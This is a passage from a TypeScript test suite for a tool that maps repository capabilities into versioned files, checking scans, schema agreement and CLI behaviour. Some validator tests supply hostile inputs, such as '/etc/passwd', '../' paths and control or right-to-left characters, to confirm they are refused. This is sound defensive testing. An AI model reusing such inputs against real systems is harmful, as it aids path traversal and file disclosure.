  it('N4: a package consumes the one in its own repository, and a third repository that cannot tell is marked', async () => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), 'mw-n4-'));
    roots.push(base);
    const two = (owner: string, core: string) => {
      const dir = repo('widgets', `https://github.com/${owner}/widgets.git`, path.join(base, owner));
      put(dir, 'package.json', JSON.stringify({ name: '@acme/widgets', version: '1.0.0', workspaces: ['packages/*'], dependencies: { '@acme/core': '^1.0.0' } }));
      put(dir, 'packages/core/package.json', JSON.stringify({ name: '@acme/core', version: core }));
      commit(dir);
      return dir;
    };
    two('acme', '1.2.0');
    two('zork', '9.9.9');
    const app = repo('app', 'https://github.com/other/app.git', path.join(base, 'other'));
    put(app, 'package.json', JSON.stringify({ name: '@other/app', version: '1.0.0', dependencies: { '@acme/core': '^1.0.0' } }));
    commit(app);
    const map = await buildCapabilityMap(findClones(base), opts);
    const up = impactOf('@acme/widgets', map.packages, undefined, { repository: 'repository:acme/widgets' })!;
    expect(up.consumes.map((c) => [c.repository, c.version])).toEqual([['repository:acme/widgets', '1.2.0']]);
    const fromApp = map.consumes.filter((e) => e.fromName === '@other/app');
    expect(fromApp.map((e) => [e.toRepository, e.ambiguous])).toEqual([
      ['repository:acme/widgets', true],
      ['repository:zork/widgets', true],
    ]);
    const core = impactOf('@acme/core', map.packages, undefined, { repository: 'repository:zork/widgets' })!;
    expect(core.consumers.filter((c) => c.depth === 1).map((c) => c.repository).sort()).toEqual(['repository:other/app', 'repository:zork/widgets']);
  });

  it('N5: a row the scan no longer finds stays while it carries what a person said it realizes', async () => {
    const dir = repo();
    await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    await stateCapability(dir, { kind: 'cli', name: 'tool', by: 'Ava', realizes: ['capability:run-the-tool'] });
    put(dir, 'package.json', JSON.stringify({ name: '@acme/tool', version: '1.0.0', private: true, bin: { tool: 'cli.js' } }));
    commit(dir);
    const result = await writeCapabilityFile(dir, await scanRepository(dir, later), { write: true });
    expect(result.keptByPerson).toEqual(['cli/tool']);
    expect(result.removed).toEqual(['package/@acme/tool']);
    commit(dir);
    const got = await readRepositoryCapabilities(dir, later);
    expect(got.capabilities.map((c) => c.name)).not.toContain('tool');
    expect(got.issues.map((i) => i.message).join('\n')).toMatch(/cli\/tool is in the file but this commit provides no such cli/);
  });

  it('N6: the JSON Schema and the code accept and refuse the same lines', () => {
    const require = createRequire(__filename);
    const formats = require.resolve('ajv-formats');
    const Ajv = createRequire(formats)('ajv/dist/2020').default;
    const addFormats = require('ajv-formats').default ?? require('ajv-formats');
    const ajv = new Ajv({ allErrors: true });
    addFormats(ajv);
    const validate = ajv.compile(JSON.parse(fs.readFileSync(path.join(__dirname, '../src/developer-repository-mapping/schema/repository-capabilities.v1.schema.json'), 'utf8')));
    const header = { schema: 'medicine-wheel/repository-capabilities', version: 1, repository: 'acme/tool' };
    const row = JSON.parse(ROW());
    const cases: [string, Record<string, unknown>, 'header' | 'row'][] = [
      ['a valid header', header, 'header'],
      ['a valid row', row, 'row'],
      ['an empty address', { ...row, address: '' }, 'row'],
      ['150 emoji in a name', { ...row, name: '🦉'.repeat(150) }, 'row'],
      ['a time without seconds', { ...row, statedAt: '2026-11-08T00:00Z' }, 'row'],
      ['a right-to-left override in a statement', { ...row, statement: 'Greets ‮.' }, 'row'],
      ['a line separator in a name', { ...row, name: 'a b' }, 'row'],
      ['a control character in the header repository', { ...header, repository: 'acme/to\u001bol' }, 'header'],
      ['a repository ending .git', { ...header, repository: 'acme/tool.git' }, 'header'],
      ['a statedBy over 200 characters', { ...row, statedBy: 'A'.repeat(201) }, 'row'],
    ];
    for (const [what, value, kind] of cases) {
      const text = kind === 'header' ? JSON.stringify(value) + '\n' : HEADER() + '\n' + JSON.stringify(value) + '\n';
      const code = parseCapabilityFile(text, { mode: 'write' }).issues.every((i) => i.severity !== 'error');
      expect([what, validate(value)]).toEqual([what, code]);
    }
    // A later version: the v1 schema refuses it, a writer refuses it, a reader reads it.
    const v2 = { ...header, version: 2 };
    expect(validate(v2)).toBe(false);
    const v6 = { ...header, version: 6 };
    expect(parseCapabilityFile(JSON.stringify(v6) + '\n', { mode: 'write' }).issues[0]?.severity).toBe('error');
    expect(parseCapabilityFile(JSON.stringify(v6) + '\n').header?.version).toBe(6);
  });

  it('N7: a root that cannot be read exits 1, help exits 0, and what a person typed that cannot be written exits 2', async () => {
    expect(fs.existsSync(CLI)).toBe(true);
    expect(cli('capabilities', 'map', '--root', path.join(os.tmpdir(), 'mw-no-such-root-261112')).code).toBe(1);
    expect(cli('capabilities', 'scan', '--help').code).toBe(0);
    const dir = repo();
    await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    expect(cli('capabilities', 'state', 'skill/greet', Array.from({ length: 56 }, () => 'word').join(' '), '--by', 'Ava', '--clone', dir).code).toBe(2);
    expect(cli('capabilities', 'state', 'skill/nobody', '--by', 'Ava', '--clone', dir).code).toBe(2);
    expect(cli('capabilities', 'show', dir, '--repository', 'acme/tool').code).toBe(0);
  });
});


// ── A decision the Factory makes (jgwill/medicine-wheel#176, jgwill/Miadi#1030) ─

/** The opening of jgwill/Miadi packages/connector/src/claude-models.ts as it reads at 20d878b6, shortened past the contract. */
const CLAUDE_MODELS = `/**
 * Which Claude Code model a new mission launches on (jgwill/Miadi#943).
 *
 * - A request that names a model launches on it. A model is a Claude Code model only: a request
 *   for another provider that names one is refused, so a model never moves a mission to a
 *   provider nobody chose.
 */
import { closeSync, openSync, readFileSync, readSync } from "node:fs";

export const MODEL_ROUTING_CONTRACT = "miadi.claude_model_routing";
/** The body mark of a request whose model Jev chooses when its brief is written. */
export const JEV_WITHIN_CLAUDE = "jev_within_claude";

export async function routeModel(
  record: ConnectorRecord,
): Promise<ModelRouting | null> {
  return null;
}
`;
const CLAUDE_MODELS_PATH = 'packages/connector/src/claude-models.ts';
const DECISION_ADDRESS = 'miadi-capability://jgwill/Miadi/decision/miadi.claude_model_routing';

describe('a decision the Factory makes', () => {
  it('is a kind of its own, with an id and an address', () => {
    expect(CAPABILITY_KINDS).toContain('decision');
    expect(kindOf('capability:decision-miadi-claude-model-routing')).toBe('decision');
    expect(capabilityId('decision', 'miadi.claude_model_routing')).toBe('capability:decision-miadi-claude-model-routing');
    expect(capabilityAddress('repository:jgwill/Miadi', 'decision', 'miadi.claude_model_routing')).toBe(DECISION_ADDRESS);
  });

  it('the model routing reader names the decision by the contract the file declares, in the words its opening comment states', () => {
    expect(miadiModelRouting(CLAUDE_MODELS)).toEqual([
      { kind: 'decision', name: 'miadi.claude_model_routing', description: 'Which Claude Code model a new mission launches on (jgwill/Miadi#943).', path: CLAUDE_MODELS_PATH },
    ]);
    expect(CODE_READERS.find((r) => r.path === CLAUDE_MODELS_PATH)?.repository).toBe('repository:jgwill/Miadi');
  });

  it('a file that no longer declares the contract or no longer routes answers no decision, and one without its opening comment answers it without words', () => {
    expect(miadiModelRouting(CLAUDE_MODELS.replace('export const MODEL_ROUTING_CONTRACT', 'const MODEL_ROUTING_CONTRACT'))).toEqual([]);
    expect(miadiModelRouting(CLAUDE_MODELS.replace('export async function routeModel(', 'export async function chooseModel('))).toEqual([]);
    expect(miadiModelRouting('export const nothing = 1')).toEqual([]);
    const bare = CLAUDE_MODELS.slice(CLAUDE_MODELS.indexOf('import'));
    expect(miadiModelRouting(bare)).toEqual([{ kind: 'decision', name: 'miadi.claude_model_routing', path: CLAUDE_MODELS_PATH }]);
  });

  it('a scan of jgwill/Miadi writes the decision as a row the next reader reads, and the map counts it', async () => {
    const dir = repo('Miadi', 'https://github.com/jgwill/Miadi.git');
    put(dir, CLAUDE_MODELS_PATH, CLAUDE_MODELS);
    const at = commit(dir);
    const scan = await scanRepository(dir, opts);
    const row = scan.fileRows.find((r) => r.kind === 'decision');
    expect(row).toMatchObject({ kind: 'decision', name: 'miadi.claude_model_routing', address: DECISION_ADDRESS, statement: 'Which Claude Code model a new mission launches on (jgwill/Miadi#943).', status: 'clear', grounding: [CLAUDE_MODELS_PATH], revision: 'pending' });
    expect(scan.capabilities.find((c) => c.nodeId === 'capability:decision-miadi-claude-model-routing')?.grounding).toEqual([`jgwill/Miadi@${at.slice(0, 12)}:${CLAUDE_MODELS_PATH}`]);

    await writeCapabilityFile(dir, scan, { write: true });
    const written = read(dir);
    expect(written.issues).toEqual([]);
    expect(written.rows.map((r) => r.kind)).toEqual(['package', 'cli', 'skill', 'decision']);

    const map = await buildCapabilityMap([dir], opts);
    expect(map.repositories[0]?.counts).toEqual({ package: 1, cli: 1, skill: 1, decision: 1, app: 0, plugin: 0, agent: 0, command: 0, hook: 0, 'mcp-server': 0 });
  });

  it('another repository holding the same file has no decision read from it', async () => {
    const dir = repo('connector');
    put(dir, CLAUDE_MODELS_PATH, CLAUDE_MODELS);
    commit(dir);
    expect((await scanRepository(dir, opts)).fileRows.some((r) => r.kind === 'decision')).toBe(false);
  });

  it('the JSON Schema accepts a decision row, and capabilities show lists it as a decision', async () => {
    const require = createRequire(__filename);
    const Ajv = createRequire(require.resolve('ajv-formats'))('ajv/dist/2020').default;
    const addFormats = require('ajv-formats').default ?? require('ajv-formats');
    const ajv = new Ajv({ allErrors: true });
    addFormats(ajv);
    const validate = ajv.compile(JSON.parse(fs.readFileSync(path.join(__dirname, '../src/developer-repository-mapping/schema/repository-capabilities.v1.schema.json'), 'utf8')));
    const row = JSON.parse(ROW({ kind: 'decision', name: 'miadi.claude_model_routing', address: DECISION_ADDRESS, grounding: [CLAUDE_MODELS_PATH] }));
    expect(validate(row)).toBe(true);
    expect(parseCapabilityFile(HEADER('jgwill/Miadi') + '\n' + JSON.stringify(row) + '\n', { mode: 'write' }).issues).toEqual([]);

    const dir = repo('Miadi', 'https://github.com/jgwill/Miadi.git');
    put(dir, CLAUDE_MODELS_PATH, CLAUDE_MODELS);
    commit(dir);
    const shown = cli('capabilities', 'show', dir);
    expect(shown.code).toBe(0);
    expect(shown.out).toMatch(/^ {2}decision miadi\.claude_model_routing — Which Claude Code model/m);
  });
});

// ── What a capability achieves, its stage, its specifications and issues (format version 2, take 261116142729) ─

describe('format version 2: what a capability achieves, where it stands, where it is specified and tracked', () => {
  const SPEC = 'rispecs/greet.spec.md';

  it('a file that uses none of it is still written as version 1, byte for byte', async () => {
    const dir = repo();
    const result = await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    expect(JSON.parse(result.text.split('\n')[0]!).version).toBe(1);
    const rows = parseCapabilityFile(result.text).rows;
    expect(renderCapabilityFile('acme/tool', rows)).toBe(result.text);
  });

  it('a person states all four on a row the scan wrote; the file becomes version 2 and every rescan keeps them', async () => {
    const dir = repo();
    await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    await stateCapability(dir, {
      kind: 'skill',
      name: 'greet',
      by: 'Guillaume',
      achieves: 'A newcomer is greeted by name before anyone asks what they want.',
      stage: 'released',
      stageGrounding: ['npm:@acme/tool@1.0.0'],
      specifications: [SPEC],
      issues: ['acme/tool#12'],
      now: opts.now,
    });
    const text = fs.readFileSync(path.join(dir, CAPABILITY_FILE), 'utf8');
    expect(JSON.parse(text.split('\n')[0]!).version).toBe(2);
    expect(rowOf(dir, 'greet')).toMatchObject({
      statedBy: SCAN_AUTHOR,
      revision: 'pending',
      achieves: { statement: 'A newcomer is greeted by name before anyone asks what they want.', statedBy: 'Guillaume' },
      stage: { stage: 'released', statedBy: 'Guillaume', grounding: ['npm:@acme/tool@1.0.0'] },
      specifications: [SPEC],
      issues: ['acme/tool#12'],
    });
    // The scan's own statement changes; what the person said stays.
    put(dir, 'skills/greet/SKILL.md', '---\nname: greet\ndescription: Greet a person warmly\n---\n');
    commit(dir);
    await writeCapabilityFile(dir, await scanRepository(dir, later), { write: true });
    expect(rowOf(dir, 'greet')).toMatchObject({ statement: 'Greet a person warmly', stage: { stage: 'released' }, issues: ['acme/tool#12'] });
    // A row the scan wrote and no longer finds stays when a person said something of it.
    fs.rmSync(path.join(dir, 'skills'), { recursive: true });
    commit(dir);
    const gone = await writeCapabilityFile(dir, await scanRepository(dir, later), { write: true });
    expect(gone.keptByPerson).toContain('skill/greet');
  });

  it('a capability no code provides yet is written down at stage specified, and a reader reads it there; without a stage it stays the file\'s claim', async () => {
    const dir = repo();
    await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    put(dir, SPEC, '# Greet\n');
    await stateCapability(dir, { kind: 'package', name: '@acme/farewell', by: 'Guillaume', statement: 'Says goodbye by name.', stage: 'specified', specifications: [SPEC], now: opts.now });
    expect(rowOf(dir, '@acme/farewell')).toMatchObject({
      address: 'miadi-capability://acme/tool/package/@acme/farewell',
      statement: 'Says goodbye by name.',
      status: 'clear',
      statedBy: 'Guillaume',
      grounding: [SPEC],
      revision: 'pending',
      stage: { stage: 'specified', grounding: [SPEC] },
      specifications: [SPEC],
    });
    // A row at no stage that the commit does not provide is still not read (CR1).
    const text = fs.readFileSync(path.join(dir, CAPABILITY_FILE), 'utf8') + ROW({ kind: 'package', name: '@acme/widgets', address: 'miadi-capability://acme/tool/package/@acme/widgets', statedBy: 'someone', grounding: ['package.json'] }) + '\n';
    put(dir, CAPABILITY_FILE, text);
    commit(dir);
    const got = await readRepositoryCapabilities(dir, later);
    const farewell = got.capabilities.find((c) => c.name === '@acme/farewell');
    expect(farewell).toMatchObject({ stage: { stage: 'specified' }, specifications: ['rise://acme/tool/rispecs/greet.spec.md'], providedBy: ['repository:acme/tool'] });
    expect(got.capabilities.map((c) => c.name)).not.toContain('@acme/widgets');
    expect(got.issues.map((i) => i.message).join('\n')).toMatch(/package\/@acme\/widgets is in the file but this commit provides no such package/);
    expect(got.issues.map((i) => i.message).join('\n')).not.toMatch(/@acme\/farewell/);
  });

  it('refuses a stage from no evidence, an unknown stage, a bare issue number, a specification outside the repository, and an achievement over 55 words', () => {
    const row: CapabilityFileRow = { kind: 'skill', name: 'x', address: 'a', statement: 'X.', status: 'clear', statedBy: SCAN_AUTHOR, statedAt: '2026-11-08T00:00:00Z', grounding: ['f'], revision: 'pending' };
    const input = { kind: 'skill' as const, name: 'x', by: 'Ava', at: '2026-11-08T00:00:00Z' };
    expect(stateCapabilityRow([row], { ...input, stage: 'released' })).toMatchObject({ error: expect.stringMatching(/read from evidence/) });
    expect(stateCapabilityRow([row], { ...input, stage: 'envisioned' as never, stageGrounding: ['x'] })).toMatchObject({ error: expect.stringMatching(/not a stage/) });
    expect(stateCapabilityRow([row], { ...input, issues: ['#12'] })).toMatchObject({ error: expect.stringMatching(/owner\/repo#n/) });
    expect(stateCapabilityRow([row], { ...input, specifications: ['../other/spec.md'] })).toMatchObject({ error: expect.stringMatching(/not a specification/) });
    expect(stateCapabilityRow([row], { ...input, specifications: ['/etc/passwd'] })).toMatchObject({ error: expect.stringMatching(/not a specification/) });
    expect(stateCapabilityRow([row], { ...input, achieves: Array(56).fill('w').join(' ') })).toEqual({ error: 'what it achieves: 56 words, the limit is 55' });
    // A row the file does not hold is added only at stage specified, and only for the file's own repository.
    expect(stateCapabilityRow([row], { ...input, name: 'y', stage: 'released', stageGrounding: ['npm:y@1.0.0'], repository: 'acme/tool' })).toMatchObject({ error: expect.stringMatching(/holds no skill\/y/) });
    expect(stateCapabilityRow([row], { ...input, name: 'y', stage: 'specified', specifications: ['spec.md'] })).toMatchObject({ error: expect.stringMatching(/holds no skill\/y/) });
    // What a person says of a row leaves its statement and revision as they were; specifications and issues add up.
    const said = stateCapabilityRow([{ ...row, specifications: ['a.md'] }], { ...input, specifications: ['a.md', 'rise://acme/other/b.md'], issues: ['acme/tool#1'] });
    expect(said).toMatchObject({ rows: [{ statement: 'X.', revision: 'pending', specifications: ['a.md', 'rise://acme/other/b.md'], issues: ['acme/tool#1'] }] });
  });

  it('the version 2 JSON Schema and the code accept and refuse the same lines', () => {
    const require = createRequire(__filename);
    const Ajv = createRequire(require.resolve('ajv-formats'))('ajv/dist/2020').default;
    const addFormats = require('ajv-formats').default ?? require('ajv-formats');
    const ajv = new Ajv({ allErrors: true });
    addFormats(ajv);
    const validate = ajv.compile(JSON.parse(fs.readFileSync(path.join(__dirname, '../src/developer-repository-mapping/schema/repository-capabilities.v2.schema.json'), 'utf8')));
    const header = { schema: 'medicine-wheel/repository-capabilities', version: 2, repository: 'acme/tool' };
    const row = JSON.parse(ROW());
    const stage = { stage: 'specified', statedBy: 'Ava', statedAt: '2026-11-16T00:00:00Z', grounding: ['rispecs/x.md'] };
    const achieves = { statement: 'Someone is greeted.', statedBy: 'Ava', statedAt: '2026-11-16T00:00:00Z' };
    const cases: [string, Record<string, unknown>, 'header' | 'row'][] = [
      ['a version 2 header', header, 'header'],
      ['a version 1 header', { ...header, version: 1 }, 'header'],
      ['a row with all four', { ...row, achieves, stage, specifications: ['rispecs/x.md', 'rise://acme/tool/rispecs/y.md', 'https://example.org/s'], issues: ['acme/tool#7'] }, 'row'],
      ['a stage it does not know', { ...row, stage: { ...stage, stage: 'envisioned' } }, 'row'],
      ['a stage with no grounding', { ...row, stage: { ...stage, grounding: [] } }, 'row'],
      ['a stage said by the scan', { ...row, stage: { ...stage, statedBy: SCAN_AUTHOR } }, 'row'],
      ['an achievement said by the scan', { ...row, achieves: { ...achieves, statedBy: SCAN_AUTHOR } }, 'row'],
      ['an achievement with a key it does not know', { ...row, achieves: { ...achieves, why: 'x' } }, 'row'],
      ['a bare issue number', { ...row, issues: ['#7'] }, 'row'],
      ['an empty issue list', { ...row, issues: [] }, 'row'],
      ['a specification outside the repository', { ...row, specifications: ['../x.md'] }, 'row'],
      ['an absolute specification', { ...row, specifications: ['/x.md'] }, 'row'],
      ['an http specification', { ...row, specifications: ['http://example.org/s'] }, 'row'],
    ];
    for (const [what, value, kind] of cases) {
      const text = kind === 'header' ? JSON.stringify(value) + '\n' : HEADER('acme/tool', { version: 2 }) + '\n' + JSON.stringify(value) + '\n';
      const code = parseCapabilityFile(text, { mode: 'write' }).issues.every((i) => i.severity !== 'error');
      expect([what, validate(value)]).toEqual([what, code]);
    }
  });

  it('capabilities state takes the four from the command line, and show prints them', async () => {
    const dir = repo();
    await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    expect(cli('capabilities', 'state', 'package/@acme/farewell', 'Says goodbye by name.', '--by', 'Ava', '--stage', 'specified', '--specification', SPEC, '--clone', dir).code).toBe(0);
    expect(cli('capabilities', 'state', 'skill/greet', '--by', 'Ava', '--achieves', 'A newcomer is greeted by name.', '--issue', 'acme/tool#3', '--clone', dir).code).toBe(0);
    expect(cli('capabilities', 'state', 'skill/greet', '--by', 'Ava', '--stage', 'built', '--stage-grounding', 'x', '--clone', dir).code).toBe(2);
    expect(cli('capabilities', 'state', 'skill/greet', '--by', 'Ava', '--stage-grounding', 'x', '--clone', dir).code).toBe(2);
    commit(dir);
    const shown = cli('capabilities', 'show', dir);
    expect(shown.code).toBe(0);
    expect(shown.out).toMatch(/package {2}@acme\/farewell \(specified\) — Says goodbye by name\./);
    expect(shown.out).toContain('specified in rise://acme/tool/rispecs/greet.spec.md');
    expect(shown.out).toContain('achieves: A newcomer is greeted by name. (Ava)');
    expect(shown.out).toContain('tracked by acme/tool#3');
  });
});

// ── Format version 3: an app, where a capability is hosted, the episodes that hold it (jgwill/medicine-wheel#177, jgwill/Miadi#1059) ─
describe('format version 3: an app, where it is hosted, and the episodes that hold it', () => {
  const HOSTING = {
    urls: ['https://acme-review.example.org'],
    deployedBy: 'v0, on Vercel',
    authoredIn: 'v0',
    change: 'Write a v0 prompt in apps/prompts/ for the person who owns the v0 project.',
    grounding: ['apps/AGENTS.md'],
  };
  const withApp = () => {
    const dir = repo();
    put(dir, 'apps/review/package.json', JSON.stringify({ name: 'acme-review', version: '0.1.0', private: true, description: 'Reviews of videos and notes.' }));
    put(dir, 'apps/AGENTS.md', '# apps\n');
    commit(dir);
    return dir;
  };

  it('a person names an app by its folder; the scan reads it there at every commit, and the file becomes version 3', async () => {
    const dir = withApp();
    const first = await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    expect(first.text).not.toContain('acme-review');
    await stateCapability(dir, {
      kind: 'app',
      name: 'acme-review',
      by: 'Guillaume',
      path: 'apps/review/',
      achieves: 'A person keeps every version of a review and cites it by one address.',
      stage: 'prototype',
      stageGrounding: ['apps/AGENTS.md'],
      hosting: HOSTING,
      episodes: ['miadi-chronicle://340', 'miadi-chronicle://340'],
      now: opts.now,
    });
    const text = fs.readFileSync(path.join(dir, CAPABILITY_FILE), 'utf8');
    expect(JSON.parse(text.split('\n')[0]!).version).toBe(3);
    expect(rowOf(dir, 'acme-review')).toMatchObject({
      kind: 'app',
      address: 'miadi-capability://acme/tool/app/acme-review',
      status: 'needs-resolution',
      statedBy: 'Guillaume',
      grounding: ['apps/review/package.json'],
      stage: { stage: 'prototype', grounding: ['apps/AGENTS.md'] },
      hosting: { ...HOSTING, statedBy: 'Guillaume', statedAt: opts.now.toISOString() },
      episodes: ['miadi-chronicle://340'],
    });
    commit(dir);
    // The scan finds it where the file says, takes its description, and keeps what the person said.
    const scan = await scanRepository(dir, later);
    expect(scan.fileRows.find((r) => r.kind === 'app')).toMatchObject({ name: 'acme-review', statement: 'Reviews of videos and notes.', grounding: ['apps/review/package.json'] });
    const rescan = await writeCapabilityFile(dir, scan, { write: true });
    expect(rescan).toMatchObject({ removed: [], keptByPerson: [] });
    expect(rowOf(dir, 'acme-review')).toMatchObject({ hosting: { deployedBy: 'v0, on Vercel' }, episodes: ['miadi-chronicle://340'], stage: { stage: 'prototype' } });
    const got = await readRepositoryCapabilities(dir, later);
    expect(got.capabilities.find((c) => c.nodeId === 'capability:app-acme-review')).toMatchObject({
      providedBy: ['repository:acme/tool'],
      stage: { stage: 'prototype' },
      hosting: { urls: HOSTING.urls, deployedBy: 'v0, on Vercel', authoredIn: 'v0', change: HOSTING.change },
      episodes: ['miadi-chronicle://340'],
    });
    expect(kindOf('capability:app-acme-review')).toBe('app');
    // A folder whose package.json names another app is not read as this one.
    put(dir, 'apps/review/package.json', JSON.stringify({ name: 'acme-other', private: true }));
    commit(dir);
    const renamed = await readRepositoryCapabilities(dir, later);
    expect(renamed.capabilities.map((c) => c.name)).not.toContain('acme-review');
    const said = renamed.issues.map((i) => i.message).join('\n');
    expect(said).toMatch(/names "acme-other", not the app "acme-review"/);
    expect(said).toMatch(/app\/acme-review is in the file but this commit provides no such app/);
  });

  it('refuses an app with no folder or a folder outside the repository, hosting with no evidence or no deployer, an address that is not http, an episode that is not an address, and a change over 55 words', async () => {
    const at = '2026-11-19T00:00:00Z';
    const base = { kind: 'app' as const, name: 'acme-review', by: 'Ava', at, repository: 'acme/tool' };
    expect(stateCapabilityRow([], { ...base, stage: 'prototype', stageGrounding: ['x'] })).toMatchObject({ error: expect.stringMatching(/--path/) });
    expect(stateCapabilityRow([], { ...base, path: '../elsewhere' })).toMatchObject({ error: expect.stringMatching(/not a folder in this repository/) });
    expect(stateCapabilityRow([], { ...base, path: '/abs' })).toMatchObject({ error: expect.stringMatching(/not a folder in this repository/) });
    expect(stateCapabilityRow([], { ...base, kind: 'skill', path: 'apps/review' })).toMatchObject({ error: expect.stringMatching(/folder of an app/) });
    const added = stateCapabilityRow([], { ...base, path: '.' });
    expect(added).toMatchObject({ rows: [{ kind: 'app', grounding: ['package.json'], status: 'needs-resolution' }] });
    const rows = 'rows' in added ? added.rows : [];
    expect(stateCapabilityRow(rows, { ...base, hosting: { deployedBy: 'v0', grounding: [] } })).toMatchObject({ error: expect.stringMatching(/read from evidence/) });
    expect(stateCapabilityRow(rows, { ...base, hosting: { deployedBy: ' ', grounding: ['x'] } })).toMatchObject({ error: expect.stringMatching(/who or what deploys it/) });
    expect(stateCapabilityRow(rows, { ...base, hosting: { deployedBy: 'v0', urls: ['ftp://x.org'], grounding: ['x'] } })).toMatchObject({ error: expect.stringMatching(/not a hosting address/) });
    expect(stateCapabilityRow(rows, { ...base, episodes: ['340'] })).toMatchObject({ error: expect.stringMatching(/not an episode/) });
    expect(stateCapabilityRow(rows, { ...base, hosting: { deployedBy: 'v0', change: Array(56).fill('w').join(' '), grounding: ['x'] } })).toEqual({ error: 'how a change reaches it: 56 words, the limit is 55' });
    // Hosting is replaced as a whole; episodes add up; the row's statement and revision stay.
    const once = stateCapabilityRow(rows, { ...base, hosting: { deployedBy: 'v0', urls: ['http://gaia:3335'], grounding: ['a'] }, episodes: ['miadi-chronicle:340'] });
    const twice = stateCapabilityRow('rows' in once ? once.rows : [], { ...base, hosting: { deployedBy: 'npm', grounding: ['b'] }, episodes: ['miadi-chronicle://568'] });
    expect(twice).toMatchObject({ rows: [{ revision: 'pending', hosting: { deployedBy: 'npm', grounding: ['b'] }, episodes: ['miadi-chronicle:340', 'miadi-chronicle://568'] }] });
    expect('rows' in twice && twice.rows[0]!.hosting?.urls).toBeFalsy();
    // On disk, the folder holds a package.json with the app's name.
    const dir = withApp();
    await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    await expect(stateCapability(dir, { kind: 'app', name: 'acme-review', by: 'Ava', path: 'apps' })).rejects.toThrow(/holds no package\.json/);
    await expect(stateCapability(dir, { kind: 'app', name: 'acme-else', by: 'Ava', path: 'apps/review' })).rejects.toThrow(/names "acme-review", not "acme-else"/);
  });

  it('the version 3 JSON Schema and the code accept and refuse the same lines', () => {
    const require = createRequire(__filename);
    const Ajv = createRequire(require.resolve('ajv-formats'))('ajv/dist/2020').default;
    const addFormats = require('ajv-formats').default ?? require('ajv-formats');
    const ajv = new Ajv({ allErrors: true });
    addFormats(ajv);
    const validate = ajv.compile(JSON.parse(fs.readFileSync(path.join(__dirname, '../src/developer-repository-mapping/schema/repository-capabilities.v3.schema.json'), 'utf8')));
    const header = { schema: 'medicine-wheel/repository-capabilities', version: 3, repository: 'acme/tool' };
    const row = JSON.parse(ROW());
    const app = { ...row, kind: 'app', name: 'acme-review', address: 'miadi-capability://acme/tool/app/acme-review', grounding: ['apps/review/package.json'] };
    const hosting = { urls: ['https://x.org', 'http://gaia:3335/review'], deployedBy: 'v0', authoredIn: 'v0', change: 'A v0 prompt.', statedBy: 'Ava', statedAt: '2026-11-19T00:00:00Z', grounding: ['apps/AGENTS.md'] };
    const cases: [string, Record<string, unknown>, 'header' | 'row'][] = [
      ['a version 3 header', header, 'header'],
      ['an app row', app, 'row'],
      ['an app with hosting and episodes', { ...app, hosting, episodes: ['miadi-chronicle://340', 'miadi-chronicle:2026-08-27-episode-340-reviews-become-choices'] }, 'row'],
      ['hosting with only who deploys it', { ...row, hosting: { deployedBy: 'npm', statedBy: 'Ava', statedAt: '2026-11-19T00:00:00Z', grounding: ['x'] } }, 'row'],
      ['hosting said by the scan', { ...row, hosting: { ...hosting, statedBy: SCAN_AUTHOR } }, 'row'],
      ['hosting with no deployer', { ...row, hosting: { ...hosting, deployedBy: undefined } }, 'row'],
      ['hosting with no grounding', { ...row, hosting: { ...hosting, grounding: [] } }, 'row'],
      ['hosting at an ftp address', { ...row, hosting: { ...hosting, urls: ['ftp://x.org'] } }, 'row'],
      ['hosting with a key it does not know', { ...row, hosting: { ...hosting, region: 'iad1' } }, 'row'],
      ['an episode by bare number', { ...row, episodes: ['340'] }, 'row'],
      ['an empty episode list', { ...row, episodes: [] }, 'row'],
      ['a kind it does not know', { ...row, kind: 'site' }, 'row'],
    ];
    for (const [what, value, kind] of cases) {
      const clean = JSON.parse(JSON.stringify(value));
      const text = kind === 'header' ? JSON.stringify(clean) + '\n' : HEADER('acme/tool', { version: 3 }) + '\n' + JSON.stringify(clean) + '\n';
      const code = parseCapabilityFile(text, { mode: 'write' }).issues.every((i) => i.severity !== 'error');
      expect([what, validate(clean)]).toEqual([what, code]);
    }
    expect(validate({ ...header, version: 4 })).toBe(false);
  });

  it('capabilities state takes an app, its hosting and its episodes from the command line, and show prints them', async () => {
    const dir = withApp();
    await writeCapabilityFile(dir, await scanRepository(dir, opts), { write: true });
    expect(cli('capabilities', 'state', 'app/acme-review', '--by', 'Ava', '--hosted-at', 'https://x.org', '--clone', dir).code).toBe(2);
    const stated = cli(
      'capabilities', 'state', 'app/acme-review', 'Reviews of videos and notes, kept in versions.',
      '--by', 'Ava', '--path', 'apps/review', '--stage', 'prototype', '--stage-grounding', 'apps/AGENTS.md',
      '--deployed-by', 'v0, on Vercel', '--hosted-at', 'https://acme-review.example.org', '--authored-in', 'v0',
      '--change', 'A v0 prompt in apps/prompts/.', '--hosting-grounding', 'apps/AGENTS.md', '--episode', 'miadi-chronicle://340',
      '--clone', dir,
    );
    expect(stated.code).toBe(0);
    commit(dir);
    const shown = cli('capabilities', 'show', dir);
    expect(shown.code).toBe(0);
    expect(shown.out).toMatch(/app {6}acme-review \(prototype\) — Reviews of videos and notes, kept in versions\./);
    expect(shown.out).toContain('hosted at https://acme-review.example.org, deployed by v0, on Vercel (Ava)');
    expect(shown.out).toContain('authored in v0: the copy here is replaced at the next import');
    expect(shown.out).toContain('change: A v0 prompt in apps/prompts/.');
    expect(shown.out).toContain('held by miadi-chronicle://340');
  });
});

describe('format version 4: plugins, components, and Stateloom systems', () => {
  const repository = 'acme/tool';
  const plugin = capabilityAddress(repository, 'plugin', 'score');
  const command = capabilityAddress(repository, 'command', 'score/review');
  const skill = capabilityAddress(repository, 'skill', 'greet');
  const system = 'rise://acme/tool/rispecs/score/score.sysdf.json@deadbee';
  const manifest = 'claude/score/.claude-plugin/plugin.json';
  const subject = {
    ...JSON.parse(ROW()),
    kind: 'plugin',
    name: 'score',
    address: plugin,
    grounding: [manifest],
  } as CapabilityFileRow;

  it('round-trips older canonical files and selects v4 only when its fields or kinds are used', () => {
    const base = JSON.parse(ROW()) as CapabilityFileRow;
    const variants = [
      ROW(),
